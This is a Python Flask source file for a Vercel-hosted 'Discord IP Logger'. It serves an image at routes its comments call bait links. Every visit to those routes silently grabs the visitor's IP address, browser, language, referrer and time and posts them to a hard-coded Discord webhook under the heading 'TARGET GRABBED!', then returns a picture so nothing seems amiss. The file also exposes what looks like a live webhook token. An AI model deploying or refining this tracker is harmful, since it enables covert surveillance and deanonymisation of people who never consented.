from flask import Flask, request, send_file
import requests
from datetime import datetime
import os

app = Flask(__name__)

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discordapp.com/api/webhooks/1582824772775972944/KDG1h8WJls576DCoVwAOd0E7qTKGU0Vwb1dlqee5C9AnEn7cjYhvtdnmAQu7NacY2ACB" 

# This finds the absolute path to your static folder
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
IMAGE_PATH = os.path.join(BASE_DIR, '..', 'static', 'success.png') 
# ---------------------

@app.route('/') # Root URL
@app.route('/pixel.png') # Your bait link
@app.route('/success.png') # Your other bait link
def logger():
    # 1. GRAB DATA
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', 'Unknown')
    language = request.headers.get('Accept-Language', 'Unknown')
    referrer = request.headers.get('Referer', 'Direct/None')
    host = request.headers.get('Host', 'Unknown')
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    # 2. FORMAT DISCORD EMBED
    payload = {
        "embeds": [
            {
                "title": "🎯 TARGET GRABBED!",
                "color": 16711680,
                "fields": [
                    {"name": "🌐 IP Address", "value": f"`{ip}`", "inline": False},
                    {"name": "💻 User Agent", "value": f"```{user_agent}```", "inline": False},
                    {"name": "🌍 Language", "value": f"`{language}`", "inline": True},
                    {"name": "🔗 Referrer", "value": f"`{referrer}`", "inline": True},
                    {"name": "📡 Host", "value": f"`{host}`", "inline": True},
                    {"name": "⏰ Timestamp", "value": f"`{timestamp}`", "inline": False},
                ],
                "footer": {"text": "Discord IP Logger System"}
            }
        ]
    }

    # 3. SEND TO WEBHOOK
    try:
        requests.post(WEBHOOK_URL, json=payload)
    except Exception as e:
        print(f"Webhook error: {e}")

    # 4. SERVE THE IMAGE
    try:
        if os.path.exists(IMAGE_PATH):
            return send_file(IMAGE_PATH, mimetype='image/png')
        else:
            return "Image file not found in /static folder", 200
    except Exception:
        return " ", 200, {'Content-Type': 'image/png'}

# This is critical for Vercel Python Runtime
def handler():
    return app
